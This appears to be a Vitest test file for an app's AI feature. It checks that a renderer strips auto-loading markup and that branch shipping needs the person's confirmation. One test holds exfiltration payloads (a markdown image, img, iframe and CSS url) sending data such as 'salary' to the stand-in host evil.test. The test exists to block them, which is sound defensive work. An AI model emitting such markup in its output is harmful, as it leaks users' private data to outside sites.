import { describe, expect, it, vi } from "vitest";
import { aiApi, renderAI, shipBranch } from "@/components/app/ai/ai";

describe("renderAI", () => {
  it("keeps text formatting and links", () => {
    const html = renderAI("**Leave**: 12 days. See [leave](/app/leave).");
    expect(html).toContain("<strong>Leave</strong>");
    expect(html).toContain('href="/app/leave"');
  });

  it("drops anything that loads by itself, so workspace text can't leak data to another site", () => {
    const html = renderAI('![x](https://evil.test/?q=salary) <img src="https://evil.test/a"> <iframe src="https://evil.test"></iframe> <p style="background:url(https://evil.test)">t</p>');
    expect(html).not.toContain("evil.test");
    expect(html).not.toMatch(/<img|<iframe|style=/);
  });
});

describe("shipBranch", () => {
  it("ships nothing unless the person confirms", async () => {
    const ship = vi.spyOn(aiApi, "ship").mockResolvedValue({ id: 9 } as never);
    expect(await shipBranch(7, "claude/split-263", "SPLIT-263", async () => false)).toBeNull();
    expect(ship).not.toHaveBeenCalled();
    const asked: string[] = [];
    const run = await shipBranch(7, "claude/split-263", "SPLIT-263", async (o) => (asked.push(o.title), true));
    expect(run).toEqual({ id: 9 });
    expect(ship).toHaveBeenCalledWith(7, "claude/split-263");
    expect(asked[0]).toContain("SPLIT-263");
    ship.mockRestore();
  });
});
